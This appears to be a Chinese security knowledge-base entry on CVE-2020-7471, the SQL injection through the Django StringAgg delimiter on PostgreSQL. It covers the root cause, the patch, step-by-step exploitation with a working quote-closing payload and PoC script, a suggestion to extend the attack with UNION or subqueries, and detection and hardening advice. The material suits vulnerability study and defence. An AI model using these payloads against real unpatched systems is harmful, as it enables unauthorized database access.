---
id: web-python-framework-django-stringagg-delimiter-sqli
title: Django StringAgg 分隔符 SQL 注入（CVE-2020-7471）：聚合模板把 delimiter 直拼进 STRING_AGG，单引号闭合改写整条查询
type: scenario
domain: web
path: web/python/framework
technique: django-stringagg-delimiter-template-sqli
aliases:
- CVE-2020-7471
- Django StringAgg SQL注入
- StringAgg delimiter 注入
- STRING_AGG 注入
- contrib.postgres 聚合注入
- Django 分隔符注入
tags:
- django
- python
- sqli
- orm
- postgresql
- stringagg
- aggregate
- delimiter
- cve-2020-7471
cve:
- CVE-2020-7471
affected_versions: Django 1.11.x < 1.11.28、2.2.x < 2.2.10、3.0.x < 3.0.3（原文/NVD 明确标注）
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V822
  verified_at: '2026-11-15T15:43:19+08:00'
  notes: 已对照原文核对 CVE-2020-7471 版本区间（1.11<1.11.28、2.2<2.2.10、3.0<3.0.3）与 NVD/原文一致；delimiter 模板直拼、Value 修复、fuzz 与闭合 PoC 均与原文及截图一致
---

## 一句话结论

Django 受影响版本中，`django.contrib.postgres.aggregates.StringAgg` 把 `delimiter` 参数以字符串格式化的方式直接嵌入 `STRING_AGG(expr, '<delimiter>')` 模板，而不是作为绑定参数；应用只要把用户可控值（例如导出功能里用户选择的列分隔符）传给 `StringAgg` 的 `delimiter`，攻击者用单引号闭合字面量并注释掉模板剩余部分，就能改写整条 SQL（CVE-2020-7471，仅 PostgreSQL 后端）。

## 原理

- **聚合模板字符串化**：`StringAgg` 定义 `function = 'STRING_AGG'`，修复前模板为 `%(function)s(%(distinct)s%(expressions)s, '%(delimiter)s'%(ordering)s)`，`__init__` 把 `delimiter` 放进模板的格式化字典；`Aggregate.as_sql()` 生成 SQL 时执行 `template % format_dict`，此时 `delimiter` 只是普通字符串，直接落进 SQL 文本。
- **为什么可注入**：`delimiter` 位于两个单引号之间，却没有经过 `Value()` 包装（Expression）进入 SQL 参数列表，也不经过数据库驱动的转义。序列化 SQL 发生在参数绑定之前，所以分隔符里的 `'` 会提前结束字符串字面量，后面的字符都被当成 SQL 语法。
- **修复方式**：补丁把 `delimiter_expr = Value(str(delimiter))` 传入聚合，模板改为不带引号的 `%(delimiter)s`。`Value` 会把值加入 sql parameter list，最终由数据库后端以参数占位符方式安全引用，攻击者无法再从分隔符跳进语法层。
- **原语验证**：原文对一组符号逐个作为 delimiter 做 fuzz，只有单引号触发 `unterminated quoted string` 错误，报错 SQL 中单引号原样出现，证明没有转义；随后 `delimiter` 设为 `')--` 可以注释掉模板尾部的 `FROM`，确认闭合成功。

## 触发条件

- Django 版本在受影响区间（1.11 < 1.11.28、2.2 < 2.2.10、3.0 < 3.0.3），且使用 PostgreSQL 后端。
- 业务代码把外部可控的字符串作为 `StringAgg(..., delimiter=...)` 的分隔符，典型场景是“用户自选列分隔符导出数据”的功能；delimiter 为固定的 `,`/`;` 等常量时不成立。
- 注入点有报错回显、布尔差异或结果集差异可供观察（原文环境开调试页）。

## 利用步骤

1. 确认目标使用 PostgreSQL 且存在把请求参数当 `StringAgg` 分隔符的导出/聚合接口（版本在受影响区间）。
2. 先用正常分隔符（如 `-`）请求，确认返回拼接结果；调试页或日志中应能看到形如 `STRING_AGG("vuln_app_info"."name", '-') AS "mydefinedname"` 的 SQL。
3. 发送单引号 `'` 作为分隔符，若返回 500 且报错为 `未结束的引用字符串`/`unterminated quoted string`，即证明 delimiter 未转义、直接进入 SQL 文本。
4. 构造闭合 payload：`-') AS "demoname" FROM "vuln_app_info" GROUP BY "vuln_app_info"."gender" LIMIT 1 OFFSET 1 --`。模板尾部 `') AS "mydefinedname" FROM ... GROUP BY ...` 被 `--` 注释，实际执行的是攻击者自定义的 `STRING_AGG(..., '-') AS "demoname" FROM ... LIMIT 1 OFFSET 1`。
5. 观察返回结果集发生变化（原文注入后只剩 `{'gender': 'male', 'demoname': 'ZhangSan-LiSi-LiMing'}`，即 LIMIT/OFFSET 被控制），确认已可改写查询结构。
6. 按需把注入段替换为子查询/UNION 读取其它表数据；PostgreSQL 下可堆叠性取决于驱动配置，单语句内用子查询更稳。

## PoC

漏洞视图核心（原文复现环境）：

```python
from django.contrib.postgres.aggregates import StringAgg

# delimiter 来自用户可控输入
payload = "-') AS \"demoname\" FROM \"vuln_app_info\" GROUP BY \"vuln_app_info\".\"gender\" LIMIT 1 OFFSET 1 --"
results = Info.objects.all().values('gender').annotate(
    demoname=StringAgg('name', delimiter=payload)
)
for e in results:
    print(e)
```

正常输出与生成 SQL（delimiter 为 `-`）：

```sql
SELECT "vuln_app_info"."gender",
       STRING_AGG("vuln_app_info"."name", '-') AS "mydefinedname"
FROM "vuln_app_info" GROUP BY "vuln_app_info"."gender"
```

```text
{'gender': 'female', 'demoname': 'LiNan-FenHao'}
{'gender': 'male', 'demoname': 'ZhangSan-LiSi-LiMing'}
```

注入后的输出（结果集被 LIMIT 1 OFFSET 1 改写）：

```text
{'gender': 'male', 'demoname': 'ZhangSan-LiSi-LiMing'}
```

单引号 fuzz 验证（原文）：`delimiter="'"` 时数据库报 `unterminated quoted string`，且报错 SQL 中单引号未被转义；`delimiter="')--"` 时报错显示 `FROM` 子句被注释掉。

## 变体与关联

- 变体：任何自定义 `Func`/`Aggregate` 模板把用户输入以 `'%(x)s'` 形式格式化进 SQL 的写法，原理相同；不只是 `StringAgg`，只要分隔符类参数没有用 `Value()` 包装即可注入。
- 变体：其它数据库的字符串聚合函数若由业务自己拼模板（如 MySQL `GROUP_CONCAT(expr SEPARATOR '<x>')` 的自定义实现），同样可能踩到分隔符直拼。
- 关联：[[web-python-framework-django-cve-2022-34265-extract-trunc-sqli]]（Django ORM 另一类“参数被当 SQL 文本格式化”的注入面）；[[web-python-framework-django-orderby-dot-column-sqli]]、[[web-python-framework-django-annotate-kwargs-alias-sqli]]（同一时期 Django 的其它 ORM 注入 CVE，注入位置分别是 ORDER BY 列名与列别名）。
- 边界：delimiter 完全由服务端常量控制时不成立；非 PostgreSQL 后端不考虑该聚合函数；修复版本中 delimiter 已参数化。

## 检测与防御

- 修复：升级 Django 至 1.11.28、2.2.10、3.0.3 或更高版本（delimiter 改为 `Value(str(delimiter))` 参数化）。
- 防御：不要把请求参数直接作为 `StringAgg` 的 delimiter；对分隔符做枚举白名单（如 `,`、`;`、`\t`、`|`）。
- 检测：SQL 日志中出现 `STRING_AGG(` 且第二参数含单引号、括号、`--`、`;` 等字符；导出接口的 delimiter 参数出现非常规字符；应用日志出现 `unterminated quoted string`、`syntax error at or near` 等数据库报错后重试行为。
- 加固：数据库账号最小权限；导出类接口对分隔符长度（1 字符）与字符集做严格校验。
